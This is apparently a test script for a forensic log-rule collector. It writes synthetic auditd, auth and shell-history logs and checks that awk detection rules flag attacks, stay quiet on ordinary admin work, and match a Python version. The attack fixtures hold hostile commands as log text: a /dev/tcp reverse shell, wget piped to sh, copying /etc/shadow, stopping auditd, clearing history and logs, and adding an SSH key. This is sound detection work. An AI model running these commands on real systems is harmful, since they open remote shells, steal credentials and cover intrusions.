#!/usr/bin/env bash
# Collector 22 (community log rules): an attack is found, ordinary work stays quiet, and the
# awk rules give the same matches as the Python version for the same audit and text logs.
set -u
cd "$(dirname "$0")/.."
A=$(mktemp -d); trap 'rm -rf "$A"' EXIT
fail=0
is() { if [ "$2" = "$3" ]; then echo "  [PASS] $1"; else echo "  [FAIL] $1: expected '$2', got '$3'"; fail=1; fi; }
has() { if grep -qF -- "$2" "$3"; then echo "  [PASS] $1"; else echo "  [FAIL] $1: '$2' not found"; fail=1; fi; }

for D in bad quiet; do
    mkdir -p "$A/$D"/{etc,root,home/anna,var/log/audit}
    printf 'root:x:0:0::/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\n' > "$A/$D/etc/passwd"
    echo Etc/UTC > "$A/$D/etc/timezone"
done
touched() {   # SERIAL SECONDS EXE SYSCALL MODE NAMETYPE FILE   one file call as auditd writes it (openat has the mode in a2)
    printf 'type=SYSCALL msg=audit(%s.5:%s): arch=c000003e syscall=%s success=yes exit=3 a0=ffffff9c a1=55d0 a2=%s a3=1b6 items=1 ppid=900 pid=902 auid=1000 uid=0 euid=0 comm="x" exe="%s" key="w"\n' "$2" "$1" "$4" "$5" "$3"
    printf 'type=CWD msg=audit(%s.5:%s): cwd="/etc"\ntype=PATH msg=audit(%s.5:%s): item=0 name="%s" inode=9 nametype=%s\n' "$2" "$1" "$2" "$1" "$7" "$6"
}
ev() {   # SERIAL SECONDS EXE ARG...   one program start as auditd writes it
    local n="$1" s="$2" e="$3" i=0 a=""; shift 3
    for x in "$@"; do case "$x" in *' '*) a="$a a$i=$(printf '%s' "$x" | od -An -tx1 | tr -d ' \n' | tr a-f A-F)" ;; *) a="$a a$i=\"$x\"" ;; esac; i=$((i + 1)); done
    printf 'type=SYSCALL msg=audit(%s.123:%s): arch=c000003e syscall=59 success=yes exit=0 ppid=900 pid=901 auid=1000 uid=0 euid=0 comm="%s" exe="%s" key=(null)\n' "$s" "$n" "${1##*/}" "$e"
    printf 'type=EXECVE msg=audit(%s.123:%s): argc=%s%s\n' "$s" "$n" "$#" "$a"
    printf 'type=CWD msg=audit(%s.123:%s): cwd="/tmp"\n' "$s" "$n"
}
{   ev 1 1765000000 /usr/bin/curl curl -fsSL http://203.0.113.9/a.sh -o /tmp/a.sh
    ev 2 1765000060 /usr/bin/base64 base64 -d /tmp/x.b64
    ev 3 1765000120 /usr/bin/chattr chattr -i /etc/ld.so.preload
    ev 4 1765000180 /usr/bin/bash bash -c 'bash -i >& /dev/tcp/203.0.113.9/443 0>&1'
    ev 5 1765000240 /usr/bin/crontab crontab /tmp/cron
    ev 6 1765000300 /usr/bin/systemctl systemctl stop auditd
    ev 8 1765000330 /usr/bin/cp cp /etc/shadow /tmp/.s
    touched 9 1765000370 /usr/bin/bash 257 441 NORMAL passwd                     # echo ... >> passwd, inside /etc
    touched 10 1765000375 /usr/bin/truncate 257 241 NORMAL /var/log/wtmp
    printf 'type=PATH msg=audit(1765000360.1:7): item=1 name="/etc/cron.d/apt-up" inode=5 nametype=CREATE\n'
} > "$A/bad/var/log/audit/audit.log"
{   echo 'Dec  6 05:50:00 web1 sshd[812]: Accepted password for root from 203.0.113.9 port 50022 ssh2'
    echo 'Dec  6 05:51:00 web1 sudo:     anna : TTY=pts/0 ; PWD=/home/anna ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow'
    echo 'Dec  6 05:52:00 web1 sshd[812]: fatal: buffer_get_string: bad string length'
} > "$A/bad/var/log/auth.log"
printf '#1765000400\nhistory -c\n#1765000420\nchmod u+s /tmp/sh && /tmp/sh\nwget http://203.0.113.9/x -O- | sh\nset +o history\n> /var/log/secure\necho k >> ~/.ssh/authorized_keys\n' > "$A/bad/root/.bash_history"

{   ev 1 1765000000 /usr/bin/apt apt upgrade -y
    ev 2 1765000060 /usr/bin/ls ls -la /var/www
    ev 3 1765000120 /usr/bin/systemctl systemctl restart nginx
    touched 5 1765000200 /usr/sbin/useradd 257 2 NORMAL /etc/passwd              # the right program for it
    touched 6 1765000210 /usr/bin/bash 257 0 NORMAL /etc/passwd                  # only read
    touched 7 1765000220 /usr/sbin/logrotate 257 241 NORMAL /var/log/wtmp
    ev 4 1765000180 /usr/bin/vim vim /etc/nginx/nginx.conf
} > "$A/quiet/var/log/audit/audit.log"
printf 'Dec  6 05:50:00 web1 sshd[812]: Accepted publickey for anna from 10.0.0.4 port 50022 ssh2\nDec  6 05:51:00 web1 CRON[9]: (root) CMD (/usr/lib/php/sessionclean)\n' > "$A/quiet/var/log/auth.log"
printf 'cd /var/www\ngit pull\ntail -f access.log | grep 500\nsudo systemctl reload nginx\ndf -h\nmake 2>&1 > /tmp/build.log\necho done > notes.txt\nHISTSIZE=5000\n' > "$A/quiet/home/anna/.bash_history"

for a in ${AWKS:-awk gawk mawk "busybox awk"}; do
    command -v "${a%% *}" >/dev/null 2>&1 || continue
    mkdir -p "$A/bin"; printf '#!/bin/sh\nexec %s "$@"\n' "$(command -v "${a%% *}")${a#"${a%% *}"}" > "$A/bin/awk"; chmod +x "$A/bin/awk"
    for D in bad quiet; do
        out="$A/out-$D"; rm -rf "$out"
        f=$(PATH="$A/bin:$PATH" DFIR_ROOT="$A/$D" bash Scripts/22_log_rules.sh --case T --output "$out" 2>"$A/err"); cp "$f" "$A/$D.json" 2>/dev/null || { cat "$A/err"; fail=1; }
    done
    grep -o '"rule":"[^"]*"' "$A/bad.json" | sort > "$A/names"
    [ -f "$A/first" ] || cp "$A/names" "$A/first"
    is "$a: same matches as the first awk" "" "$(diff "$A/first" "$A/names")"
    is "$a: ordinary work gives no suspicious finding" 0 "$(grep -o '"is_suspicious":true' "$A/quiet.json" | wc -l | tr -d ' ')"
done
has "one finding for many rules together" 'different attack rules matched within one hour' "$A/bad.json"
has "command from hex in the audit log"   '/dev/tcp/203.0.113.9/443' "$A/bad.json"
has "file made in cron.d"                 '/etc/cron.d/apt-up' "$A/bad.json"
has "time from the log, not of the run"   '"event_time":"2025-12-06T05:' "$A/bad.json"
has "history line split into commands"    'history /root/.bash_history' "$A/bad.json"
has "rule author is named"                '"rule_author":"' "$A/bad.json"
has "account file written by a shell, with a relative name" 'Account Or Sudo File Changed By A Shell Or Script' "$A/bad.json"
has "sign-in log emptied"                 'Security Log Emptied Or Deleted' "$A/bad.json"
has "history switched off"                'Shell History Switched Off' "$A/bad.json"
has "key added with >>, seen in a history" 'SSH Key List Changed By A Shell Or Script' "$A/bad.json"
is  "matches at least 12 rules"           yes "$([ "$(wc -l < "$A/names")" -ge 12 ] && echo yes)"

if command -v python3 >/dev/null 2>&1; then
    # same events for both: audit and auth log only
    mkdir -p "$A/py"; cp "$A/bad/var/log/audit/audit.log" "$A/bad/var/log/auth.log" "$A/py/"; rm "$A/bad/root/.bash_history"
    DFIR_ROOT="$A/bad" bash Scripts/22_log_rules.sh --case T --output "$A/out-py" 2>/dev/null | xargs cat | grep -o '"rule_id":"[^"]*"' | cut -d'"' -f4 | sort > "$A/ids-awk"
    python3 Tools/hawk_core.py logs "$A/py" -o "$A/pyout" >/dev/null 2>&1
    cat "$A"/pyout/*/*.json | grep -o '"SigmaId": "[^"]*"' | cut -d'"' -f4 | grep . | sort -u > "$A/ids-py"
    is "awk and Python find the same rules" "" "$(diff "$A/ids-awk" "$A/ids-py")"
fi
[ "$fail" = 0 ] && echo "All log rule tests passed." || exit 1
